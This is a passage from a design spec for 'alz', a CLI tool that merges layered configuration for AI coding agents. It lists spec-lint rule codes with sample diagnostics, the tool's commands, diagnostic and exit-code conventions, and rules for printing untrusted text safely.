| SPEC181 | lint | architect | an element id defined twice among the living architectures | `error [spec] specs/orders/architecture.md:40: SPEC181 ARC-ORD-003 is defined twice; first at specs/orders/architecture.md:12` |
| SPEC182 | lint, archive | architect | an ADDED element id that is used already | `error [spec] specs/changes/refunds/design.md:36: SPEC182 ARC-ORD-003 is used already; an id is never reused` |
| SPEC183 | lint | architect | an element id whose prefix is not its context's, or no context's | `error [spec] specs/payments/architecture.md:9: SPEC183 ARC-ORD-004 does not have the prefix of the context payments` |
| SPEC184 | lint, archive | architect | a MODIFIED or REMOVED element id that the living architecture of its context lacks | `error [spec] specs/changes/refunds/design.md:60: SPEC184 ARC-ORD-019 is not in specs/orders/architecture.md` |
| SPEC185 | lint | architect | an element id that appears twice in one change | `error [spec] specs/changes/refunds/design.md:70: SPEC185 ARC-ORD-007 appears twice in this change` |
| SPEC201 | trace, warning | engineering-manager | a requirement that no task covers | `warning [spec] specs/changes/refunds/deltas.md:5: SPEC201 REQ-ORD-021 has no task` |
| SPEC202 | trace, warning | the builders | a requirement that no test names | `warning [spec] specs/changes/refunds/deltas.md:5: SPEC202 REQ-ORD-021 has no test` |
| SPEC203 | trace, warning | api-architect | a requirement that no operation's `x-req` lists | `warning [spec] specs/changes/refunds/deltas.md:5: SPEC203 REQ-ORD-021 has no contract operation` |
| SPEC204 | trace, warning | api-architect | a requirement that no journey's `x-req` lists | `warning [spec] specs/changes/refunds/deltas.md:5: SPEC204 REQ-ORD-021 has no journey` |
| SPEC205 | trace with `--scenarios`, warning | qa-engineer | a requirement that no hidden scenario covers | `warning [spec] specs/changes/refunds/deltas.md:5: SPEC205 REQ-ORD-021 has no hidden scenario` |
| SPEC211 | trace, warning | engineering-manager | a task of the change whose criteria name no requirement | `warning [spec] backlog/tasks/task-42.3 - Refund form.md: SPEC211 the task names no requirement` |
| SPEC212 | trace in the hub | author of the task, test or contract | an id named in a criterion, a test, an `x-req` or a `Covers:` line that no living spec and no open change defines | `error [spec] reports/app.json: SPEC212 REQ-ORD-099 at test/refund_test.dart:40 is not defined` |
| SPEC213 | trace in the hub | the builders, api-architect | a REMOVED requirement that a test, an `x-req` or a journey still names | `error [spec] reports/api.json: SPEC213 REQ-ORD-008 at openapi.yaml:212 is removed by this change and still named` |
| SPEC214 | trace in the hub | author | a trace report that is not valid JSON or not in the report format | `error [spec] reports/app.json: SPEC214 not a trace report` |
| SPEC220 | trace at the plan or verify gate | engineering-manager (plan), qa-engineer (verify) | a measure below the gate's threshold | `error [spec] specs/changes/refunds/: SPEC220 tests cover 7 of 9 requirements; the verify gate needs 100 percent` |
| SPEC301 | archive | domain-expert | a MODIFIED or REMOVED requirement whose block changed after its `Based on` commit | `error [spec] specs/changes/refunds/deltas.md:20: SPEC301 REQ-ORD-007 changed in specs/orders/spec.md after its Based on commit; rebase the delta` |
| SPEC302 | archive | author | a `Based on` commit at which git cannot give the spec or the architecture: an unknown commit, a file the commit lacks, a commit or blob that a shallow or partial clone does not hold, or a file larger than 1 MiB or not valid UTF-8 there | `error [spec] specs/changes/refunds/deltas.md:21: SPEC302 git cannot read specs/orders/spec.md at the Based on commit` |
| SPEC303 | archive | domain-expert | an archive folder of the same name that exists already | `error [spec] specs/archive/2027-01-15-refunds/: SPEC303 the archive folder exists already` |
| SPEC304 | archive | architect | a MODIFIED or REMOVED element whose block changed after its `Based on` commit | `error [spec] specs/changes/refunds/design.md:60: SPEC304 ARC-ORD-003 changed in specs/orders/architecture.md after its Based on commit; rebase the design` |
| SPEC305 | archive | author | a merged `spec.md` or `architecture.md` that does not read back as planned: other blocks or another order, a block whose content is not its planned text, a line outside the merged spans whose fenced state changed, or a fenced code block that a merged block opens and does not close inside it | `error [spec] specs/orders/spec.md: SPEC305 REQ-ORD-021 does not read back where the merge puts it; a fenced code block may be left open` |
| SPEC306 | archive | author | a change whose MODIFIED and REMOVED blocks need more than 64 distinct pairs of a living file and a `Based on` commit | `error [spec] specs/changes/refunds/deltas.md:812: SPEC306 the change needs more than 64 reads of the history; rebase the deltas onto fewer commits` |
| SPEC307 | archive | author | a link in a merged block that names `specs/changes/` itself, the folder of another open change, or a path inside it | `error [spec] specs/changes/refunds/deltas.md:31: SPEC307 the link names specs/changes/returns/, the folder of another open change, which moves when that change is archived` |
| SPEC401 | contract in the hub | api-architect | a breaking change to an operation that no MODIFIED or REMOVED delta of an open change covers | `error [spec] reports/api-contract.json: SPEC401 a breaking change to getOrder, and no open change modifies or removes REQ-ORD-004` |
| SPEC402 | contract in the producing repository | api-architect | an operation added or changed since the base without valid `x-req` ids | `error [spec] api/openapi.yaml: SPEC402 createRefund has no x-req` |
| SPEC403 | contract in the hub | author | a contract report that is not valid JSON or not in the report format | `error [spec] reports/api-contract.json: SPEC403 not a contract report` |
| SPEC901 | all | author | a link, which no command follows | `error [spec] specs/orders/spec.md: SPEC901 a link; the spec commands do not follow links` |
| SPEC902 | all | author | a file larger than 1048576 bytes | `error [spec] specs/orders/spec.md: SPEC902 larger than 1 MiB; not read` |
| SPEC903 | all | author | a file that is not valid UTF-8 | `error [spec] specs/orders/sources/S-4.md: SPEC903 not valid UTF-8; not read` |
| SPEC904 | lint, trace, archive | domain-expert | a store of more than 10000 entries | `error [spec] specs/: SPEC904 more than 10000 entries; the rest is not read` |

**Limits.** The rules check form, not meaning. They do not tell whether a requirement's subject is
the user, whether a response joins two behaviours with "and", whether a scenario's values are
concrete, or whether a decision, story or invariant that a link line names exists. A clause whose
own text holds `, when ` or `, if ` is split there. The contents of images, design-tool nodes and
raw sources, reference links, and which number an id takes next are not checked. Nor is whether a
design is sound, whether an element says what it should, or whether an `Addresses:` line is true:
the design rules check only that the ids line up, and the design gate's reviewers and the owner
judge the rest. A change on the fast lane is told by its missing `proposal.md`, its one ADDED or
MODIFIED requirement and its `Board:` line, not by whether it adds a screen, an operation, a
migration or a security rule, which the fast lane excludes (gr-spec §6). Keeping hidden scenarios
from builders rests on the hooks of TASK-185.7 and on instructions: an agent that runs a spec
command with `--scenarios`, or reads the folder in a way the hooks do not see, can read them. None
of this is a security boundary: whoever can change the store can change what it says, and the review
of the change sees both. The `Based on` check of `alz spec archive` sees only the history of the
branch it runs on: a change archived on another branch since this one left the default branch is not
seen, so archive is run on a branch that is up to date with the default branch (the teammate guide
of TASK-185.11 asks for it). An agent can run `alz spec archive` as a person can; the guard is the
review of its diff in the pull request, as for any other change under `specs/`. The pull request
that archives a change is merged only while it is up to date with the default branch, with `alz spec
archive` run again after each rebase or merge from it (in GitHub, the branch protection rule that
requires branches to be up to date before merging), because a change that another pull request
archived in the meantime is seen only by a new run.

---

## 10. CLI

Streams, diagnostics, exit codes and how untrusted text is printed: §10.1.

| Command | Does |
|---|---|
| `alz init [--stack <source>]… [--hub <dir>]` | Scaffold a repo manifest with these layers, then `.layer/`. `--hub` also adds the hub's `layer/`, pinned to its newest `layer-v*` tag. Then resolves the stack and, with a named commit identity, sets the repo-local git identity (§9.4). A source that is not there to read yet (a `path:` directory that does not exist, a fetch that fails, a ref that does not resolve) only gets a note that `alz build --adopt` will do it. Any other problem with the stack or with a declaration (a refused source, a schema error, a layer that may not declare `commit_identity` or `account`) is printed as a warning, nothing is written (a refused `account` declaration also stops `init` from setting the commit identity), and `init` still exits 0 because the scaffold succeeded; `alz build` fails on the same problem. `--kind layer` scaffolds a new layer. |
| `alz build [--adopt]` | Resolve, merge, render, write, update the lock. Warns when the effective git identity differs from the named commit identity (§9.4). `--adopt` also adopts hand-written config (§4.3) and sets the repo-local git identity. |
| `alz check [--skip-identity] [--lock-only]` | Rebuild in memory and fail if the repo differs from it or from the lock (for CI and the Stop hook), or if the effective git identity differs from the named commit identity (§9.4). `--skip-identity` skips the identity check, for CI runners and for people other than the owner. `--lock-only` compares the repository with `layer.lock` alone and reads no layer outside the repository, no cache and no network, so CI needs no credential for a private layer; it is a drift check, not a security check (§10.4). *Planned (TASK-180.5):* when `layer.yaml` has `docs`, both forms also run the docs check (§9.5). |
| `alz check docs` | *Built for the repo role (TASK-180.3); the sources rules are planned (TASK-180.4); decision-55.* Check this repository's docs against the rules of its `docs.role` (§9.5) and print each finding as `<path>:<line>` with its rule id. Reads only the repository, writes nothing, never fetches, and, once TASK-180.4 builds DOC201, runs git only to ask which files of the sources folder it tracks (the built check runs none). Takes no option. Exits 0 when no rule found anything (warnings included), 1 on any finding or error, 2 for a usage error (§10.3 "`alz check docs`"). |
| `alz ls [--live]` | List what the stack builds and the layer that decides each item. `--live` also asks Claude what it loaded (one short model call) and fails on any built item it did not load. |
| `alz explain <type> <name>` | Show which layers contributed to an item, in order, with the merged result. |
| `alz diff` | Show the effective change a pending build would make. |
| `alz doctor` | Check account dirs for collisions, target versions vs. adapter expectations, unfilled slots, budgets. *Planned (TASK-50.4):* per repository, by name only, a named account folder that does not exist and an account variable `set outside alz`, adding `mise or direnv is active here` when `__MISE_DIFF` or `DIRENV_DIFF` exists (never reading their values). Nothing is shared by default (decision-17), so no item is reported as not linked; at most one informational line per account folder names the items that are links. The blocked folders (`~/.claude-alz-blocked`, `~/.codex-alz-blocked`) are not counted as accounts, and one that exists gets a warning, since Claude creates a missing folder at a blocked start. The account folders are `CLAUDE_CONFIG_DIR`, `~/.claude` and `~/.claude-*` only; `ALZ_ACCOUNT_DIRS` is not read. Prints a static notice that workspace trust is per account (§7.13, §9.1). |
| `alz lint [--layer <path>]` | Validate a layer: schema, leak guard, slot declarations. |
| `alz run <tool> [--account <name>] [args…]` | *Planned (TASK-50.3).* Start `claude` or `codex` on the account resolved for the working directory (§7.13), or with `--account <name>` for this run only; `--account default` uses the default account, and the `alz` shell function passes an `alz use` choice as `--account`. Arguments and exit code pass through unchanged. It fails closed before anything starts, exits non-zero and never uses the default account or a newly declared one when the tool or account is unknown, when the account's folder does not exist (it lists the folders that exist by name only), or when in an allowed repository a cache miss (it says to run `alz build`) or a changed declaration or source (it says to run `alz account allow`) skips the layer step. An account variable set outside alz is kept with a warning unless `--account` is given. Needs no shell hook and never fetches. |
| `alz use <tool> --account <name>`, `alz use <tool> --reset` | *Planned (TASK-50.6).* Set that tool's account for the current terminal until `--reset`; a `cd` does not undo it. The choice lives in unexported variables of the `alz` shell function, never in the environment. It fails closed as `alz run` does. Needs the hook from `alz activate`; without it, changes nothing, prints the `eval` line to add, and exits non-zero. |
| `alz activate zsh\|bash` | *Planned (TASK-50.6).* Print the shell hook for `eval "$(alz activate zsh)"`. It defines the `alz` shell function that `alz use` needs and, when loaded and at each prompt where the working directory changed, sets or unsets each target's account variable and its `ALZ_SET_*` marker (§7.13). When a named account cannot apply it warns and always sets the variable to the missing named folder, the recorded account (cache miss, same source) or the blocked folder, never to a newly declared account or the default account. Its evaluated output holds only `export NAME='value'` and `unset NAME` lines; messages go to standard error. |
| `alz account which [--use <target>=<name>]…` | Print the resolved account per target and its source (`use`, `environment`, `user config`, `layer`, `default`), the reason for each skipped step, and the paths of `accounts.yaml` and `allowed.yaml` (§7.13). `--use` is how the `alz` shell function passes an `alz use` choice (TASK-50.6); nothing in the environment is read as one. When a named account fails closed it prints `layer step skipped (<reason>); fails closed`, what the hook applies (the missing folder, the recorded account or the blocked folder) and the fix command. Prints the `alz account allow` command only when an allowed entry has changed, and lists each valid `allowed.yaml` entry whose root does not exist here as a stale approval (root quoted, `~` for `$HOME`). Warnings go to standard error. Never fetches, runs git or writes. Exits 0 when every target resolves (warnings included), 1 when any target fails closed, 2 for a usage error. |
| `alz account allow [--remove]` | Show the account this repository's layers name per target, the declaring layer, its source, `ref` and revision, and ask the person to confirm by typing each distinct account name; then, under a lock file, record the repository's real root, the per-target map and the source in `allowed.yaml`, replacing any entry for that root (§7.13, §9.1). `--remove` shows the recorded entry, asks for its names the same way, and removes this root's entry under the same lock file. Both refuse and change nothing without a terminal (standard input and standard error the same terminal) or inside an agent session, checked before any file system call; there is no `--yes`, and `--yes`, `-y` or any other option or argument is a usage error. They refuse, changing nothing, in every state of `allowed.yaml` that the reader ignores, and never repair it. On a cache miss `allow` changes nothing and says to run `alz build`. Until it runs, and after the map or the source changes, a layer-named account does not apply. Exits 0 when done, when it is already allowed or when there is nothing to remove, 1 when it refuses or the person does not confirm, 2 for a usage error. *Planned (TASK-175.9):* on Windows both refuse before anything else and exit 69 (§7.13, §10.1). |
| `alz account init <name> [--share <item>]… [--dry-run]` | *Planned (TASK-50.5).* Create the account folders for `<name>` with mode `0700`; by default nothing else (decision-17). Each `--share <item>` links that item to the default folder's copy, if it exists there, with a warning that names its limits; it accepts only the items listed in §7.13 (`agents`, `commands`, `CLAUDE.md`, `skills`, `plugins`, `settings.json`, `projects`, `AGENTS.md`, `sessions`, `memories`) and rejects any other before planning. Claude's `skills/` and `plugins/` are linked entry by entry, keeping `synced/` and `.trash/` per account. Refuses the names `default`, `alz-blocked` and the configured `default_name`. `--dry-run` lists every folder it would create, every item it would link and every existing item it would move aside (rename in the same folder to `<item>.alz-backup-<UTC timestamp>`), and changes nothing. Otherwise it plans everything first, stops on any problem, and prints each backup's path. Rerunning it with the same arguments changes nothing, except to link entries added since to a shared `skills/` or `plugins/`. |
| `alz memory migrate [--apply <plan>]` | *Built (TASK-153.9.3, decision-51).* Copy this repository's Claude auto memory from every account folder into the project store (§7.14 "Migrating existing memory"). Without `--apply`, print the plan (each note to copy, keep under a suffixed name, skip with its reason, and the `MEMORY.md` lines to add) and change nothing; `--apply <plan>` applies it only when the plan is still the one printed. Never overwrites a store file other than `MEMORY.md`, which it backs up first and merges, and never changes an account folder. Needs `memory` in the repo manifest; never fetches. Refuses and changes nothing without a terminal or inside an agent session, as `alz account allow` does; there is no `--yes`. Exits 0 when done or when there is nothing to migrate, 1 when it refuses, the plan changed, a note was skipped for a secret finding or a write failed, 2 for a usage error. |
| `alz memory use account\|project` | *Built (TASK-153.9.5.2, decision-52).* Print the line to add to, or the key to remove from, your `.claude/settings.local.json` so that Claude's memory for this repository is your account's own folder (account mode) or the project store (project mode); alz never writes that file (§4.5). Prints the file's state (whether it exists and whether git tracks it), the mode today and a reminder to keep the file out of git, and writes nothing. Needs `memory.id`. Reads no account folder, so an agent may run it. Exits 0 when it printed, 1 when it refuses (`memory-use`: no repository, a `layer.yaml` it cannot use, no `memory.id`), 2 for a usage error (§7.14 "Memory mode"). |
| `alz spec lint [--change <id> [--gate <gate>]] [--scenarios]` | *Built (TASK-185.2; decision-57).* Check the spec store of this repository (§9.6) and print each finding as `<path>:<line>` with its rule id. `--change` checks one open change, `--gate` adds the rules of that gate (§7.15), and `--scenarios` also reads the hidden scenarios. Reads only the repository, writes nothing, never fetches and starts no process. Exits 0 when it found no error (warnings included), 1 on any error, 2 for a usage error. |
| `alz spec archive <id> [--dry-run]` | *Built (TASK-185.3.1, TASK-185.3.2; decision-60).* Merge the change's deltas into the living specs and its design's architecture deltas into the living architecture, rewriting the relative links of the blocks it moves, and move the change to the archive (§9.6 "Archive"), inside `specs/` only: the one exception to never overwriting a file alz did not generate (§4.3). Lints the store as the merge leaves it and prints the diff before it writes; on any finding, a conflict included, it changes nothing. `--dry-run` prints the diff and writes nothing. Its `Based on` check needs the history of every commit it names, so a CI job checks out the full history. Exits as `alz spec lint` does. |

**Planned commands.** These are not built yet; the table above lists the commands that are (and the other planned ones, each marked in its row).

| Command | Does |
|---|---|
| `alz update [<layer>]` | *Planned (TASK-99).* Re-resolve refs to the newest matching versions and rebuild. |
| `alz publish` | *Planned (TASK-100).* Lint, then tag `v<version>` on a layer repo (no push without `--push`). |
| `alz spec trace [--change <id> [--gate plan\|verify]] [--report <path>]… [--scenarios]` | *Planned (TASK-185.4).* Reads only the repository it runs in. In a repository without a spec store, print its trace report as JSON: the ids its tests, contract and journeys name. In the repository that holds the store, combine the store, the board, its own sources and each `--report` file inside it into how the change's requirements are covered by tasks, tests, contract operations, journeys and, with `--scenarios`, hidden scenarios, as JSON and Markdown (§9.6 "Trace"); with `--gate`, fail when a measure is below the gate's threshold (§7.15). Exits as `alz spec lint` does. |

Expose these as mise tasks in each repo: `mise run alz:build`, `alz:check`, etc.

**Implementation:** Rust (decision-21, decision-39), one binary built with the toolchain that
mise pins. Dependencies are kept minimal.

### 10.1 Output and exit codes

decision-26 (TASK-55.3). This section applies to every command; each command's own text adds to
it.

**Streams.** What a command reports goes to standard output: the summary of `alz lint`, the lists
of `alz ls` and `alz explain`, the lines of `alz account which`, help and the version.
Diagnostics (errors and warnings), usage errors and the internal-failure message go to standard
error.

**Diagnostic line.** Each diagnostic is one line on standard error:

```text
<level> [<code>] <where>: <message>
```

- `<level>` is `error`, `warning` or `note`. A note says what a command did or found that is
  not a problem, such as how `--adopt` took a file; it never changes the exit code (TASK-55.6).
- `<code>` is a short kebab-case name that the spec gives, for example `layer`, `manifest`,
  `no-manifest`, `lock`, `yaml`, `yaml-tag`, `source` or `cache`. The code is part of the
  contract. The message is part of it only where the spec quotes it.
- `<where>` locates the problem:
  - a file of a layer is `<layer>:<path>`, where `<layer>` is the layer's name, or, while the name
    is not known (its `layer.yaml` did not parse or did not pass the schema), the layer
    directory or stack entry as it was given;
  - a file of the repository, such as `layer.yaml` or `layer.lock`, is its path from the
    repository root;
  - a YAML or JSON error adds `:<line>:<column>`, both counted from 1, the column in characters;
  - when nothing can be located, `<where>: ` is left out.
- `<message>` says what is wrong, on the same line.

**Schema errors** (TASK-55.3). A schema error names the field by its key path and says what is
wrong. It never prints the field's value.
- A key path joins field names with `.` and writes the n-th item of a list as `[<n>]`, counted
  from 0: `account.claude`, `stack[1].ref`, `workspace.add_dirs[0]`.
- A field name that the spec defines is printed as it is.
- A key taken from the file, such as an unknown field or a duplicate key, is printed in single
  quotes. Its control and format characters are removed (class 1 below), and it is cut after 64
  code points, counted after that removal, with `…` added when it is cut. A single quote inside
  the key is written twice, as in a YAML single-quoted scalar (`it's` is printed `'it''s'`), so
  the key cannot close its own quotes and pass the rest as message text; a backslash is printed
  as it is, and the cut counts the key's own code points, never the added quotes. Such a quoted
  key is the only text from the file that a YAML, JSON or schema diagnostic may hold.

**Merge diagnostics** (TASK-55.5). These are the codes of §7 and §9.2. Each names the layer and
the file as `<where>`.

| Code | Level | Raised for |
| --- | --- | --- |
| `frontmatter` | error | a block that is not closed (`frontmatter is not closed with '---'`), a block that is not a mapping (`frontmatter must be a YAML mapping`), a Markdown file without a block that is not valid UTF-8 (§4.1) |
| `instructions` | error | an instruction file's unknown field or `mode` (§7.1) |
| `agent` | error | an agent's schema: name (the file stem), description, unknown tool, skill name, `memory`, `permission_mode`, a native key with a neutral field, `mcpServers`, `mcp_servers` or `hooks` in native fields; an overlay's fields other than `extends` and `mode` (§7.2) |
| `agent-duplicate` | error | a second base definition of an agent (§7.2) |
| `agent-overlay` | error | an overlay's `extends` (`extends is required` when it is missing) or `mode`, or removing a tool from an agent without a tool list (§7.2) |
| `agent-replace` | warning | an overlay that replaces the whole body (§7.2) |
| `tool-widen` | error | an overlay that widens a tool, or `allow_widen` in a public layer (§7.2) |
| `skill` | error | a skill directory without `SKILL.md`, a name that is not kebab-case or not the directory's, a missing description (§7.3) |
| `command` | error | a command's schema (§7.4) |
| `skill-command-clash` | error | a skill and a command with one name in one layer (§7.4) |
| `slot` | error | a `provides_slots` entry without its skill, or a `requires_slots` entry that is not a skill name (§7.3) |
| `slot-missing` | error with `strict_slots: true`, else warning | a slot that no layer fills, at `<layer>:layer.yaml` or the preloading agent's file; the warning comes with a stub skill (§7.3) |
| `slot-command` | error | an agent that preloads a command (§7.3, §7.4) |
| `hooks` | error | a hook's schema, an id used twice in one layer or already used (or disabled) by a more general layer, a disable entry with other fields (§7.5) |
| `hook-locked` | error | disabling a locked hook (§7.5) |
| `workflow` | error, or warning | a looser value of a key an earlier layer set without an override, and a change to a locked key (errors); each override and each entry of `overrides` that changes nothing an earlier layer set (warnings), at `<layer>:layer.yaml` without a line (§7.15 "Merging", "Locks") |
| `permissions` | error | the schema of `permissions.yaml` (§7.6) |
| `permission-floor` | error | removing a deny rule of a more general layer, a `default_mode` looser than a floor, or setting a floor field back to `false` (§7.6) |
| `permission-shadowed` | warning | a rule in both `allow` and `deny`, without `<where>` (§7.6) |
| `mcp` | error | a key that is not a server id, a definition's schema, an `mcp.enable` entry that no layer defines (§7.7) |
| `models` | error, or warning | the schema of `models.yaml`, an alias key that is not a target, an agent model that is not an alias; the warning is an alias without a model for a target (§7.8) |
| `settings` | error | a top-level key that is not a target, a target value that is not a mapping, a first-class or reserved native key, a floor key made looser or of another kind (§7.9) |
| `protected-variable` | error | a protected or malformed variable name (§7.9) |
| `rule` | error | a rule's schema (§7.10) |
| `passthrough` | warning, or error | the warning for each passthrough file (§7.11); the error for a folder in `targets/` that is not a known target (§4.1) |
| `leak-forbid` | error | a `forbid_patterns` match or a refused entry (§9.2) |
| `leak-secret` | error | a value that looks like a token (§7.7, §9.2) |
| `leak-email`, `leak-host` | warning | an email address or a private host name in a public layer (§9.2) |
| `identity` | error, warning or note | a `commit_identity` declared by a layer that may not declare it, or by several client layers (§7.12; a warning in `alz init`); the commit identity step of §9.4: a note outside a git repository, and each finding or problem as a warning in `init` and `build` and as an error in `check` (§10.3); an error in `init` and `build --adopt` when the check after a write fails (§9.4) |
| `account` | error, or warning | an `account` declared by a layer that may not declare it, or by several client layers (§7.13; a warning in `alz init`) |
| `account-allow` | error, or note | a refusal of `alz account allow` or `--remove`; the note of `alz build` and `alz check` (§7.13 "Trust", §10.3) |
| `account-declaration-ignored` | warning | an `account` declaration that `alz account which`, `alz account allow` and the note ignore because its layer may not declare it (`alz build` reports it as `account`) |
| `account-changed` | warning | an allowed repository whose layers now declare another map or source, with the old and new values (§7.13 "Trust") |
| `account-foreign` | warning | an account variable set outside alz (§7.13 "Values set outside alz") |
| `account-home` | warning | `HOME` is not an absolute path, so neither account file is read and no folder is set (§7.13) |
| `account-file-ignored` | warning | `accounts.yaml` or `allowed.yaml` ignored by §7.13 "Both files", or because it is not valid YAML |
| `account-xdg-relative` | warning | an `XDG_CONFIG_HOME` or `XDG_STATE_HOME` that is not absolute, so the file is looked for in the default place |
| `account-file-in-work-tree` | warning | `accounts.yaml` inside a git work tree |
| `account-config-shape` | warning | `accounts.yaml`'s top level, or its `folders`, is not a mapping (§7.13 "User config") |
| `account-config-key` | warning | an unknown key in `accounts.yaml` |
| `account-config-default-name` | warning | a `default_name` that is not an account name |
| `account-default-name-folder` | warning | a `default_name` that is also an account folder's name |
| `account-config-folder` | warning | an ignored `folders` key or entry |
| `account-config-duplicate` | warning | two `folders` keys that resolve to one directory with different accounts |
| `account-allowed-shape` | warning | `allowed.yaml`'s top level is not a list (§7.13 "Allow state") |
| `account-allowed-entry` | warning | an ignored `allowed.yaml` entry, or entries with the same root, by position |
| `unresolved` | error | a reference to a more general layer that is not there: an overlay or `extend` rule without a base, an instruction `replace` or `remove` without a block to act on, disabling an unknown hook, a hook of the same layer or one already disabled, a role or default naming an unknown alias (§7.1, §7.2, §7.5, §7.8, §7.10) |

`alz lint` checks each layer alone (§10) and leaves out `unresolved`. `alz build` reports it.
A diagnostic found by merging layers, such as `permission-floor`, `hook-locked`, a duplicate id
or `protected-variable`, names the file without a line and column. A schema error found while
reading one file adds them where it can.
`permission-shadowed` is the one merge warning without `<where>`: the allow rule and the deny rule
can come from different layers, so the message names the rule only.

How values print in these messages:
- An item name that passed its grammar (an agent, skill, command, rule, hook or server id) is
  printed as it is.
- A key that did not pass is printed quoted, as above.
- A value that a person needs in order to act, such as a deny rule or a tool entry, is printed
  stripped (class 1 below).
- A value refused as a protected variable or as a secret is never printed.

**Build and command diagnostics** (TASK-55.6). These are the codes of §4.3, §4.5, §5.3, §8 and
§10.3.

| Code | Level | Raised for |
| --- | --- | --- |
| `collision` | error | a path the build writes that exists and is not alz's own, is a link or lies under one, or is not a regular file; a file in a managed folder that is not alz's own (§4.3); an `AGENTS.override.md` anywhere in the repository, which hides the generated `AGENTS.md` from Codex (target-facts §8.4); a note from `alz diff` for each such path |
| `check` | error | in `alz check`, a generated file that is missing, differs from a fresh build or is stale, a `layer.lock` that is out of date, and a `.gitattributes` block that is missing or out of date (§4.3, §10.3); in `alz check --lock-only`, a listed file that is missing or differs, an unlisted file in a managed folder, the lock's own lines and `commit_generated: false` (§10.4) |
| `write` | error | the repository could not be listed or written by `alz build` or `alz check`: a failure of the operating system, a folder with too many entries, or a folder that became a link while the build ran (§4.3), or a working directory alz cannot open |
| `budget` | error | an `AGENTS.md` longer than `instructions_max_lines` or `instructions_max_bytes`, its Commits section included (§7.1) |
| `line-ends` | warning | a file the build copies from a layer that starts with `#!` and holds a carriage return (§4.3 "Line ends") |
| `protected` | warning | a file that a layer ships at a protected path, which the build leaves out (§4.5) |
| `layer` | error | a file or folder name with a control or format character (§5.3), a source of a generated header that holds a control or format character or `-->` (§4.3) |
| `passthrough` | error | a passthrough path that is the path of a generated file after case folding (§4.3, §7.11) |
| `target` | error | a target that has no adapter (§8); from TASK-109, adapter output that fails an output check of §8.0; from TASK-127, a security item a target cannot enforce that its layers did not opt out of (§8.0) |
| `memory` | error | several client layers that may declare an account, so a `memory.id` has no one client for its store (§7.14) |
| `claude-agent` | error | an agent with an empty tools list, whose model is not a Claude model value, or with a native whole number beyond 64 bits, which alz cannot write (§8.1) |
| `memory-migrate` | warning | with `memory.id` set, an account folder whose `projects/<key>/memory/` for this repository holds `*.md` names that the project store lacks; in `alz build` and `alz doctor`, never `alz check` (§7.14 "Detecting unmigrated memory") |
| `memory-migrate` | error | `alz memory migrate` refuses (no person at a terminal, no `memory.id`, a cache miss, a key or store it cannot use, a plan that changed) or stops after a write failed (§7.14 "Moving existing memory") |
| `spec` | error | a finding of `alz spec lint` or `alz spec archive` (§9.6 "Findings"), each at `<path>` or `<path>:<line>` with its rule id; or, with no rule id, the spec store that the operating system cannot read, and the errors of `alz spec archive` at a path of the store: a lock that is held or fails, a check that fails before a write, a write that fails and each file it could not put back or remove, a clock that gives no date, and Windows (§9.6 "Archive") |
| `spec` | warning | in `alz spec archive`, a finding of the merge that does not refuse it, and a temporary file that a complete run could not remove (§9.6 "Archive") |
| `spec` | note | in `alz spec archive`, a note of the merge, and each file that a failed write put back, `restored` (§9.6 "Archive") |
| `memory-use` | error | `alz memory use` refuses: no repository here, a `layer.yaml` that cannot be used, or no `memory.id`, so there is no project store (§7.14 "Memory mode") |
| `claude-memory` | warning | a layer that sets `block_reads_outside` while the manifest sets `memory`: Claude then neither loads nor saves memory in the project store (§7.14) |
| `tool-scope` | warning | an agent tool with a scope, which Claude cannot keep (§8.1) |
| `hook-on-fail` | warning | `on_fail: deny` on an event where Claude cannot block, or cannot block on a crash (§8.1); from TASK-127 for unlocked hooks only, and a locked one is the error `target` (§8.0) |
| `adopt` | error, or note | `--adopt` without a repo layer inside the repository, each problem of the adoption plan; the note says how a native file was adopted (§4.3) |
| `explain` | error | `alz explain` for a name the merged result does not have (§10.3) |
| `ls` | error | `alz ls --live`: no claude target, a probe that failed, a built item Claude did not load (§10.3) |
| `claude` | warning | a line that Claude printed on its standard error or as non-JSON output during `alz ls --live` |
| `init` | error | `alz init` where a `layer.yaml` exists, with a name that is not a layer name, or with a hub tag that is not a git ref (§10.3) |
| `docs` | error, or warning | `alz check docs`: a finding of a rule of the catalogue (§9.5 "Findings", with its rule id), a file or folder it cannot read (DOC904), and a `layer.yaml` without `docs` (errors); an `allow` entry that keeps no finding back (a warning) (§9.5 "The allow-list", §10.3) |

**Adapter codes.** (decision-40, TASK-109) A diagnostic that an adapter returns (§8.0) has one of
two kinds of code:
- a shared adapter code: `models`, `tool-scope` or `hook-on-fail`, each with the level and the
  meaning the tables above give it;
- an adapter's own code, `<id>-<word>`: the adapter's target id (§5.2), `-`, and groups of
  lower-case ASCII letters and digits joined by single `-`, at most 64 characters in all. The
  Claude adapter's own codes are `claude-agent` and `claude-memory`. A code that the tables give to the core is never an
  adapter's own code, even when it starts with an adapter's id and `-`, so an adapter with the id
  `account` cannot raise `account-allow`. The tables list the codes of the adapters built into alz.

The output checks of §8.0 report every failure as the error `target`, so the level is always
error: a path that is not a safe relative path, a path outside the adapter's territory, a path
only the core writes, output past the file and size limits, a code that is neither a shared
adapter code nor one of the adapter's own codes, and a coverage report that leaves out, adds or
repeats a security item. From TASK-127 so is a security item a target cannot enforce that its
layers did not opt out of (§7.6, §8.0). These reasons add no code to the tables: each is the code
`target`.

**Exit codes.**
- 0: the command did what was asked, with or without warnings.
- 1: it failed, which includes any error diagnostic.
- 2: a usage error.
- 70: an internal failure, which is a bug in alz.

A command whose own text states other codes, such as `alz account which` (§10), uses those.

**Exit code 69** (planned, TASK-175.9; decision-53). 69 means that the command is not available on
this platform. Only `alz account allow` and `alz account allow --remove` on Windows exit with it
(§7.13 "Account files and `alz account allow` on Windows"), and `alz spec archive` on Windows
(§9.6 "Archive"). It is `EX_UNAVAILABLE` of
`sysexits.h`, as 70 is `EX_SOFTWARE`. A script can tell it apart from 1, which `allow` gives when
it refuses for a reason a person can fix or when the person does not confirm.

**Untrusted text** is printed in exactly one of three classes:
1. **Stripped**, in diagnostics. Every control and format character is removed, line feed
   included: U+0000 to U+001F, U+007F to U+009F, U+2028, U+2029 and every character of the
   Unicode general category Cf, from the Cf table of Unicode 17.0.
2. **Escaped**, for text a person decides on, such as the layer source that
   `alz account allow` shows before it asks. The text is printed in double quotes, and nothing
   is removed:
   - printable ASCII (U+0020 to U+007E) stays as it is;
   - `"` and `\` get a backslash before them;
   - every other character is written `\u{XXXX}`, in upper-case hexadecimal with at least four
     digits.

   So two texts that differ only by an invisible or look-alike character never print alike.
3. **Usage output.** Help, usage lines and usage errors are the argument parser's own text, with
   its own line feeds; only their stream and exit code are part of the contract. The argument
   fragments that text repeats are stripped as in class 1, so no line feed, carriage return,
